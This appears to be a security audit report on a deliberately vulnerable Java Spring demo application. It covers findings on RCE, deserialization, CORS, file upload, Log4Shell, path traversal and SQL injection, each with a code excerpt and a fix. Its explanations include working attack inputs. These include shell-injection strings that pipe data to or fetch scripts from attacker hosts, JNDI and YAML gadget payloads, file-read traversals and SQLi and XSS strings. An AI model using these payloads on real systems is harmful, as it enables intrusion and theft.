
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure Deserialization in Unprotected RMI Endpoint (no serialization filter, no SecurityManager)
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-502
- **Evidence**:
```
Server obj = new Server();
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The remote object is exported with `UnicastRemoteObject.exportObject(obj, 0)` and the registry is created with `LocateRegistry.createRegistry(1099)` with no `System.setSecurityManager(...)` policy, no `sun.rmi.registry.registryFilter` / `sun.rmi.transport.serialFilter` and no `ObjectInputFilter` (JEP 290). The default JDK RMI registry/DGC is fully unauthenticated: any network client that can reach TCP 1099 (and the anonymous callback ports opened by `exportObject(..., 0)`) can invoke `Registry.bind/rebind/unbind` and, more importantly, trigger the built-in DGC (`DGCClient`/`DirtyData` referrer stream) which calls `ObjectInputStream.readObject()` on attacker-supplied bytes. By serializing a gadget-chain object (Commons-Collections, Spring,ROME, etc. via ysoserial) the attacker achieves remote code execution on the RMI server/JVM, and the same payload can be turned back against clients that look up the `Hello` stub. Because port 0 is used for the export, the connection is also opened from an arbitrary ephemeral source port, defeating simple host-based filtering.

### [MEDIUM] Unauthenticated / Unrestricted RMI Registry Bound on All Interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
```
- **Explanation**: `createRegistry(1099)` starts an RMI registry on every interface with no access control whatsoever (no SecurityManager, no RMI SSL/`createRegistry(port, clientProp, serverProp)` with transport protocols restricted to RMI/SSL, no firewall binding to loopback). Anyone reaching the host can enumerate/rebind stubs (`Registry.bind`, `rebind`, `unbind`, `list`) and replace the legitimate `Hello` stub with a malicious remote object — a classic RMI stub-hijacking / registry-poisoning vector that redirects other consumers to attacker-controlled code, in addition to enabling the deserialization attack above. Plaintext RMI also means traffic and stubs can be tampered with on-path.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/codeinject")
    public String codeInject(String filepath) throws IOException {

        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The unsanitized `filepath` request parameter is concatenated into a string that is executed by `/bin/sh -c`. Although `ProcessBuilder` is given an argument array, wrapping it in `sh -c` re-enables shell metacharacter parsing, so any shell syntax in the parameter is interpreted. An unauthenticated attacker can append arbitrary commands, e.g. `GET /codeinject?filepath=/tmp;id;cat /etc/passwd` or `/tmp;curl http://attacker/$(cat /etc/shadow)`. Because the process output is read back and returned in the HTTP response, this is a fully weaponized, in-band RCE (data exfiltration, webshell drop, lateral movement) running with the privileges of the application user. The endpoint has no authentication or authorization check either.

### [CRITICAL] Command Injection via HTTP `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The attacker-controlled `Host` header is concatenated directly into a shell command executed with `sh -c`. The `Host` header is fully controllable by any client (including via tools such as curl `--header`), so an attacker can inject shell metacharacters: `Host: x; id; cat /etc/passwd`, or chain commands with `` ` ``/`$( )` substitution. Command output is returned to the attacker, giving unauthenticated in-band remote code execution. Even without metacharacters, passing an arbitrary attacker-supplied host to `curl` also yields an SSRF primitive against internal services, and the header value is written to logs (log-injection/credential-leak vector).

### [MEDIUM] Command execution protected only by a blacklist filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
        String filterFilePath = SecurityUtil.cmdFilter(filepath);
        if (null == filterFilePath) {
            return "Bad boy. I got u.";
        }
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The only defence is a denylist check on the value, which is then still concatenated into a string handed to `sh -c`. Blacklists over shell metacharacters are routinely bypassed (unfiltered/alternate separators and expansion constructs such as newlines, `$()`, backticks, `${IFS}`, URL/Unicode-encoded or double-encoded variants depending on what `cmdFilter` blocks), so the same in-band RCE described above is typically reachable on this "fixed" endpoint as well. The correct fix is to drop `sh -c` entirely and pass the argument as a plain argv element, e.g. `new ProcessBuilder("ls", "-la", path)`, with validation of `path` against an allowlist of expected directories.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Origin Reflection with Credentials Allows Cross-Domain Data Theft
- **File**: `src/main/java/org/joychou/controller/Cors.java:26`
- **CWE**: CWE-942
- **Evidence**:
```java
    @GetMapping("/vuln/origin")
    public String vuls1(HttpServletRequest request, HttpServletResponse response) {
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
        return info;
    }
```
- **Explanation**: The `Origin` request header is copied verbatim into `Access-Control-Allow-Origin` while `Access-Control-Allow-Credentials: true` is also returned. There is no whitelist validation at all, so *any* attacker-controlled site (`https://evil.com`) can issue `fetch('https://target/cors/vuln/origin', {credentials: 'include'})` (or XHR) from a victim's browser. Because credentials are allowed, the victim's session cookie is attached, the server echoes back `Access-Control-Allow-Origin: https://evil.com`, and the browser hands the authenticated response body to the attacker's JavaScript. Any endpoint protected only by cookie authentication becomes readable cross-origin, resulting in full theft of authenticated user data (and, if a POST/PUT variant exists with a matching mapping, state-changing actions). The same pattern also defeats any CSRF protection that relies on the same-origin policy.

### [MEDIUM] Wildcard CORS Header Exposes Sensitive User Information to Any Site
- **File**: `src/main/java/org/joychou/controller/Cors.java:33`
- **CWE**: CWE-942
- **Evidence**:
```java
    @GetMapping("/vuln/setHeader")
    public String vuls2(HttpServletResponse response) {
        // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
        response.setHeader("Access-Control-Allow-Origin", "*");
        return info;
    }
```
- **Explanation**: The endpoint unconditionally returns `Access-Control-Allow-Origin: *`, which instructs every browser to permit any website's JavaScript to read the response body. The handler serves personal data (`info` = name and phone number), so an attacker who hosts a page can silently fetch this endpoint from a victim's browser and exfiltrate the record. Even though cookies are not sent with a wildcard policy, the endpoint is unauthenticated and returns user PII, so the wildcard policy turns a supposedly same-origin data source into a globally readable one and enables correlation/tracking of victims.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Deserialization of User-Controlled Cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The raw value of the attacker-supplied `rememberMe` cookie is base64-decoded and fed directly into a plain `ObjectInputStream.readObject()` with no class filtering, no `ObjectInputFilter`, no integrity (HMAC/signature) check and no authentication. An attacker can craft any gadget chain present on the classpath (e.g. `CommonsCollections5` as shown in the Javadoc comment, plus CB/BeanShell/Spring chains) and send it as the cookie. During `readObject()` the gadget's `equals`/`hashCode`/`readObject` hooks execute, giving unauthenticated remote code execution on the server (the demo payload literally launches a calculator). Impact: full host compromise.

### [CRITICAL] Jackson Polymorphic Deserialization with `enableDefaultTyping()` on Request Parameter (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90`
- **CWE**: CWE-502
- **Evidence**:
```
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` is explicitly deprecated as unsafe because it lets JSON declare the concrete class to instantiate (`["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://attacker/x","autoCommit":true}]`). The `payload` request parameter is fully attacker controlled and is deserialized into `Object.class`, so any classpath gadget (JNDI/JdbcRowSetImpl, Spring's `Jdk7o178483MethodAccessor`, c3p0 `WrapperConnectionPoolDataSource`, etc.) can be triggered. This yields JNDI/LDAP redirection and, via a malicious remote codebase or local gadget, arbitrary code execution — unauthenticated RCE. The commented-out `JndiRealmFactory` payload in line 87 documents the intended exploit.

### [MEDIUM] Deserialization Protected Only by Class Blacklist (Bypassable)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-184
- **Evidence**:
```
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
```
- **Explanation**: The `/rememberMe/security` handler deserializes untrusted cookie data and relies on `AntObjectInputStream`, a deny-list based filter. Deny-lists are inherently incomplete: any gadget class not enumerated (e.g. Spring/Spring-BeanUtils, c3p0, Groovy `MethodClosure`, ROME, or classes newly added to the classpath) will deserialize and execute, and the same cookie endpoint accepts base64 arbitrary byte streams. Additionally the caught `InvalidClassException` message is echoed back to the caller (line 81), leaking the internal class-name block list and helping the attacker enumerate accepted/rejected gadgets. A positive control (`ObjectInputFilter`/`ValidatingObjectInputStream` allow-list) plus an integrity-protected remember-me token is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Remote Code Execution via Fastjson AutoType Deserialization of User Input
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
    @RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
    @ResponseBody
    public String Deserialize(@RequestBody String params) {
        // 如果Content-Type不设置application/json格式，post数据会被url编码
        try {
            // 将post提交的string转换为json
            JSONObject ob = JSON.parseObject(params);
            return ob.get("name").toString();
```
- **Explanation**: The `/fastjson/deserialize` endpoint takes the raw HTTP request body and hands it directly to `JSON.parseObject(String)`. Fastjson honors the `@type` field (autoType is enabled by default in fastjson 1.2.24–1.2.68 unless `ParserConfig.getGlobalInstance().setSafeMode(true)` / `autoTypeSupport` is explicitly disabled), so an unauthenticated attacker can force the parser to instantiate arbitrary classes on the classpath and drive their setters/fields. Using well-known gadget chains (e.g. `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with attacker-supplied `_bytecodes`, `com.mysql.cj.jdbc.MysqlDataSource` + `autoDeserialize`, JNDI via `com.sun.rowset.JdbcRowSetImpl` / `Jdk7u21` style chains, or Bypass404/Bypass66 whitelist bypasses) the attacker achieves arbitrary code execution or SSRF/credential leakage on the server. The endpoint requires no authentication, making this remotely exploitable RCE. The file's own `main()` demonstrates a working `TemplatesImpl` bytecode gadget against the same parser, confirming that gadget classes are present on the classpath.

### [HIGH] Insecure Deserialization Feature Enabled (`Feature.SupportNonPublicField`) with TemplatesImpl Gadget
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:32-33`
- **CWE**: CWE-502
- **Evidence**:
```
        String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAoAAwAiBwA2BwAlBwAmAQAQc2VyaWFsVmVyc2lvblVJRAEAAUoBAA1Db25zdGFudFZhbHVlBa0gk/OR3e8+...\"], \"_name\": \"lightless\", \"_tfactory\": { }, \"_outputProperties\":{ }}";
        JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The code parses a full `TemplatesImpl` payload containing embedded, base64-encoded Java bytecode (`_bytecodes`) — the class defines `<clinit>`/`open -a Calculator` and executes on transformation. Shipping/using a payload like this in the repository confirms (a) a vulnerable fastjson build whose autoType blacklist can be bypassed, and (b) that JDK internal gadget classes are reachable. Any attacker who reaches the parsing code path can submit the same structure to obtain arbitrary class loading and execution; `Feature.SupportNonPublicField` additionally removes the "private field" barrier that normally makes many gadget chains fail, widening the exploitable surface for the whole application.

### [LOW] Verbose Exception Details Reflected to the Client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Fastjson parse errors (e.g. `autoType is not support. com.xxx.Yyy`, `expect '{', actual @`) are echoed verbatim to the caller. This gives an attacker an oracle for black/white-list enumeration — he can iterate over candidate classes and confirm which gadget/allow-listed classes exist on the target classpath, which directly accelerates exploitation of the deserialization flaw above and leaks internal package/version information.

## src/main/java/org/joychou/controller/FileUpload.java

## Security Review — `src/main/java/org/joychou/controller/FileUpload.java`

### [CRITICAL] Path Traversal / Arbitrary File Write via unsanitised multipart filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
            byte[] bytes = file.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The `filename` of the multipart request is fully attacker‑controlled and is concatenated directly into the destination path with **no** validation, canonicalisation or containment check. A request such as `multipart/form-data` with `filename="../../../../opt/tomcat/webapps/ROOT/shell.jsp"` (or `../crontab`, `../WEB-INF/...`, `../<deploy>/config/application.properties`) makes `Files.write()` create/overwrite a file anywhere the JVM user can write. Combined with dropping a JSP/JSPX webshell into the web root (or overwriting startup scripts, `.bashrc`, ssh `authorized_keys`, cron files) this yields remote code execution. `Files.write` also silently truncates/overwrites existing files, so any file the app user can write can be replaced. The endpoint has no visible authorisation check and no extension/content filtering at all.

### [HIGH] Arbitrary File Deletion through user-controlled path passed to `deleteFile()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```
            logger.error("[-] Suffix error: " + Suffix);
            deleteFile(filePath);
            return "Upload failed. Illeagl picture.";
```
- **Explanation**: `filePath` is built as `UPLOADED_FOLDER + multifile.getOriginalFilename()` (line 92) from the raw client filename and is then handed to `deleteFile()`, which performs `new File(filePath).delete()` with no containment in `/tmp`. An attacker uploads a file named e.g. `../../../../etc/hosts` (or `../../../../opt/tomcat/webapps/ROOT/index.jsp`): the suffix check fails, and the traversal path is deleted instead of the temporary file. Any regular file the application user has delete permission on (its parent directory must be writable) can be destroyed by an unauthenticated request → denial of service / destruction of application or system files. The same flawed `filePath` is used at lines 125 and 148.

### [HIGH] Path Traversal in the "picture" upload write path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
            byte[] bytes = multifile.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: Although the extension is whitelisted and the content is checked with `ImageIO.read()`, the filename is still concatenated without normalisation, so `filename="../../../../var/www/html/avatar.jpg"` writes an attacker-supplied file outside `/tmp` with attacker-chosen directory. Any image-extension file can be planted/overwritten in served directories (defacement of static content) or into a directory that is later interpreted, and it allows overwriting existing application files with an image extension. It also defeats the `deleteFile()` cleanup logic (see above).

### [MEDIUM] Pre-validation write of arbitrary content to attacker-named temp file (shared static path)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:178`
- **CWE**: CWE-434
- **Evidence**:
```
        UUID uuid = Generators.timeBasedGenerator().generate();
        randomFilePath = UPLOADED_FOLDER + uuid + suffix;
        // 随机生成一个同后缀名的文件
        File convFile = new File(randomFilePath);
        boolean ret = convFile.createNewFile();
        if (!ret) {
            return null;
        }
        FileOutputStream fos = new FileOutputStream(convFile);
        fos.write(multiFile.getBytes());
```
- **Explanation**: The raw, completely unvalidated upload body is written to disk *before* any of the three checks run, with a file extension taken verbatim from the client filename (`suffix` may be `.jsp`, `.php`, `.html`, ...). When the suffix or MIME check rejects the upload the code deletes `filePath` (original filename) — never `randomFilePath` — so the rejected, attacker-controlled content persists in the world-writable `/tmp` directory. Additionally `randomFilePath` is a **static** field shared by all threads/requests: concurrent uploads overwrite it, so one request can create a predictable-path file for another, and `deleteFile(randomFilePath)` (line 132) can delete a different user's in-flight upload (race/TOCTOU and cross-request interference). If `/tmp` is ever served statically, used as a template/work directory, or reachable through an LFI, the leftover file becomes directly executable/consumable.

### [MEDIUM] Reflected XSS via unescaped filename in response body / flash attribute
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:154`
- **CWE**: CWE-79
- **Evidence**:
```
        return String.format("You successfully uploaded '%s'", filePath);
```
- **Explanation**: `uploadPicture()` is annotated with `@ResponseBody` and echoes the raw `filename` back into the HTTP response. `StringHttpMessageConverter` supports `*/*`, so a request with `Accept: text/html` (or browser MIME sniffing on a `text/plain` response with an HTML payload) causes the attacker-supplied filename — e.g. `<img src=x onerror=alert(1)>.jpg` or `<svg onload=...>` — to be interpreted as HTML, giving reflected XSS in the application origin (cookie/session theft, same-origin request forgery). The same unescaped value is placed into the flash attribute at lines 65‑66 (`"You successfully uploaded '" + UPLOADED_FOLDER + file.getOriginalFilename() + "'"`) and rendered by `uploadStatus.html`; if that template uses unescaped output (`th:utext` / `[[...]]` inline JS), the filename becomes a stored XSS payload as well.

### [LOW] Log injection through user-controlled filename/suffix
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:106`
- **CWE**: CWE-117
- **Evidence**:
```
            logger.error("[-] Suffix error: " + Suffix);
```
- **Explanation**: `Suffix`, `mimeType`, `filePath` and the `IOException` message (lines 124, 147, 161/165) are logged verbatim from attacker input. Embedded CR/LF (`filename="a.jpg\r\n[WARN] c.x - admin login bypassed"`) allows forging log entries, poisoning audit trails and, in some log viewers/ELK pipelines, injecting fake records that can be used to mask an attack or trigger downstream parsers.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT Session Cookie Missing HttpOnly Flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```java
String token = JwtUtils.generateTokenByJavaJwt(loginUser);
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` JWT is created with `Secure` but without `cookie.setHttpOnly(true)`. Because the flag is absent, the token is readable from client-side JavaScript via `document.cookie`. Any XSS flaw anywhere on the same origin (or any injected script) can read and exfiltrate this JWT, allowing full session/token hijacking and impersonation of the authenticated user for the cookie's 1-day lifetime. The cookie should be marked `HttpOnly` (and ideally `SameSite`) to prevent script access.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4j JNDI Injection (Log4Shell) via unsanitized logged user input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:19`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The `token` request parameter is passed directly into Log4j's logging API without sanitization. Any Log4j2 version in the vulnerable range (2.0 – 2.14.1, and partially patched 2.15/2.16 releases with leftover features) performs message-lookup substitution such as `${jndi:ldap://host/x}`, `${jndi:rmi://...}`, `${jndi:dns://...}` on logged strings. An unauthenticated attacker sends e.g. `GET /log4j?token=${jndi:ldap://attacker.com/exp}`; the log statement triggers a JNDI lookup to an attacker-controlled LDAP/RMI server, which can return a remote reference (or, on older JVMs / with gadget libraries on the classpath, an object) that gets instantiated and loaded — resulting in remote code execution on the server, plus SSRF/internal-network scanning and DNS/HTTP exfiltration of data through the lookup URL. The `main()` method in the same file confirms the payload pattern is intentionally reachable. Remediation: upgrade to Log4j 2.17.x+, remove the JndiLookup class (`log4j2.formatMsgNoLookups=true` as a temporary mitigation), and never log raw request data without validation/encoding.

### [MEDIUM] Reflected Cross-Site Scripting via unencoded reflection of request parameter
- **File**: `src/main/java/org/joychou/controller/Log4j.java:21`
- **CWE**: CWE-79
- **Evidence**:
```java
        return token;
```
- **Explanation**: The `@RestController` method echoes the raw `token` parameter back into the response body with no encoding or output sanitization. Because `StringHttpMessageConverter` advertises `*/*`, a request bearing `Accept: text/html` is negotiated to `Content-Type: text/html`, so a payload such as `/log4j?token=<svg/onload=alert(document.cookie)>` (or `"><img src=x onerror=...>`) is rendered and executed by the victim's browser. This enables session/token theft, forced actions, and phishing in the context of the application origin, and is trivially weaponizable via a crafted link. Remediation: return `text/plain`/`application/json` explicitly (`produces = MediaType.APPLICATION_JSON_VALUE`) and HTML-encode any user input that must be rendered.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Unauthenticated Arbitrary File Read via Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {

        logger.info("Working directory: " + System.getProperty("user.dir"));
        logger.info("File path: " + imgFile);

        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
```
- **Explanation**: The `filepath` request parameter is passed straight from the HTTP query string into `new File(...)` / `Files.readAllBytes(...)` with no canonicalization, no base-directory confinement and no check for `../`, absolute paths or URL-encoded sequences (`%2e%2e%2f`, `..%252f`, `....//`, etc.). Because the file contents are returned Base64-encoded in the response body, an attacker can read any file the JVM user can read: `GET /path_traversal/vul?filepath=../../../../etc/passwd`, `/proc/self/environ` (leaking env vars/secrets), `../../root/.ssh/id_rsa`, application config files (`application.properties`, JDBC credentials), or Spring Boot/`WEB-INF` sources. This yields full disclosure of credentials and keys, which typically leads to full host/account compromise.

### [LOW] Log Injection / Forged Log Entries via User-Controlled Path
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:41`
- **CWE**: CWE-117
- **Evidence**:
```
        logger.info("File path: " + imgFile);
```
- **Explanation**: The raw, unsanitized request parameter is concatenated into a log statement. An attacker can inject CR/LF (`%0d%0a`) or ANSI/terminal escapes in `filepath`, producing fake log lines (spoofed "login"/"error" entries) to poison SIEM/log-analysis pipelines, or escape sequences to garble console output for operators viewing `catalina.out`.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] QLExpress Expression Language Injection → Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22`
- **CWE**: CWE-95 (Eval Injection, leads to CWE-94 Code Injection)
- **Evidence**:
```
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is passed verbatim as a QLExpress script to `ExpressRunner.execute()` with an empty context and **no sandboxing / method allow-list / `QLExpressRunStrategy` restrictions**. QLExpress scripts can construct arbitrary Java objects and invoke arbitrary methods, so an unauthenticated attacker gets full remote code execution inside the JVM. The comment in the file already demonstrates the canonical payload — loading and instantiating a class from a remote URL:

  ```
  url = 'http://sb.dog:8888/';
  classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
  classLoader.loadClass('Hello').newInstance();
  ```

  Equivalent payloads such as `new java.lang.ProcessBuilder(new java.lang.String[]{"/bin/bash","-c","id"}).start()` allow executing OS commands, reading/writing files, exfiltrating environment variables/secrets and pivoting into the internal network. The endpoint has no authentication or authorization check, so any network-reachable client can trigger it. The result is also echoed back in the response, giving the attacker immediate command output.

  Remediation: never evaluate user-supplied scripts; if dynamic expression evaluation is required, restrict it with `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` plus an explicit method allow-list (as done in `sec`), and/or use a whitelist of predefined expressions with parameter binding, behind authentication.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec` (unsanitized `cmd` parameter)
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The unauthenticated `GET /rce/runtime/exec?cmd=` parameter is passed straight into `Runtime.exec()` with no allow‑listing, validation, or authentication check. Any remote attacker can execute arbitrary operating system commands with the privileges of the application user (e.g. `?cmd=/bin/cat%20/etc/passwd`, `?cmd=id`, reverse shells, data destruction, credential theft from the host). The command output is echoed back in the HTTP response, making this a fully interactive RCE primitive.

### [CRITICAL] OS Command Injection via `ProcessBuilder` with `/bin/sh -c`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: User input from the `cmd` query parameter is handed to a shell interpreter (`/bin/sh -c`), so shell metacharacters are fully interpreted (`;`, `|`, backticks, `$()`, redirection). Example: `/rce/ProcessBuilder?cmd=cat /etc/shadow; curl attacker.tld|sh`. This yields arbitrary remote command execution and the output is returned to the attacker in the response body.

### [CRITICAL] Remote Code Execution / Script Injection through Nashorn `load()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is concatenated into a JavaScript source string that is evaluated by the Nashorn engine. Nashorn exposes Java classes, so remote attacker‑controlled script is executed on the server:
  1. Direct injection by breaking out of the string literal, e.g. `?jsurl=");java.lang.Runtime.getRuntime().exec("touch /tmp/pwned` — arbitrary Java/OS code execution.
  2. Remote script loading, e.g. `?jsurl=http://attacker/x.js`, which runs any JS on the server (as documented in the class comment with `Runtime.getRuntime().exec`).
  Additionally, the URL is fetched server‑side with no scheme/host restriction, giving an SSRF primitive (internal network probing, access to cloud metadata endpoints such as `http://169.254.169.254/`).

### [CRITICAL] Deserialization of Untrusted Data via SnakeYAML `Yaml.load()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses the default `Constructor`, which instantiates arbitrary Java types named in the YAML document. An attacker supplies a SnakeYAML gadget payload (e.g. `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]] ]]`, exactly as shown in the Javadoc) and the server downloads and executes attacker‑controlled bytecode → unauthenticated remote code execution. (Contrast with `/rce/sec/yarm`, which correctly uses `SafeConstructor`.)

### [CRITICAL] Remote Code Execution via `GroovyShell.evaluate()` on user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` request parameter is compiled and executed as Groovy code with a default `GroovyShell` (no `SecureASTCustomizer` / compilation sandbox). Any unauthenticated visitor can run arbitrary Groovy/Java code, including `"cmd /c ...".execute()` or `Runtime.getRuntime().exec(...)`, achieving full remote code execution on the host.

### [LOW] Sensitive Information Disclosure Through Raw Exception Output
- **File**: `src/main/java/org/joychou/controller/Rce.java:53`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Exceptions from the command execution path are returned verbatim to the client. The message leaks internal details (absolute paths, class names, OS/user context, whether a binary exists) that help an attacker fingerprint the host and refine the command‑injection payloads exposed by the endpoints above. The same pattern appears at line 79.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
            // sqli vuln code
            Statement statement = con.createStatement();
            String sql = "select * from users where username = '" + username + "'";
            logger.info(sql);
            ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement and executed with `Statement`. An attacker can close the literal and append arbitrary SQL, e.g. `GET /sqli/jdbc/vuln?username=' or '1'='1` dumps every row of the `users` table, and `username=' union select user(),version(),database()-- ` or stacked/`load_file()`/`into outfile` payloads (depending on DB account privileges) allow full data exfiltration and, on misconfigured MySQL accounts, file read/write and remote code execution. The endpoint is unauthenticated and returns the query result in the HTTP response, so the data leak is direct.

### [CRITICAL] SQL Injection due to misuse of PreparedStatement (no placeholders)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
            String sql = "select * from users where username = '" + username + "'";
            PreparedStatement st = con.prepareStatement(sql);

            logger.info(st.toString());
            ResultSet rs = st.executeQuery();
```
- **Explanation**: `PreparedStatement` is created from an already-built string that concatenates the user-controlled `username`. Since no `?` placeholders are used and no parameter is bound, this is functionally identical to `Statement` and fully injectable (`/sqli/jdbc/ps/vuln?username=joychou' or 'a'='a`). The code gives a false sense of safety; the same data-exfiltration/takeover impact as above applies.

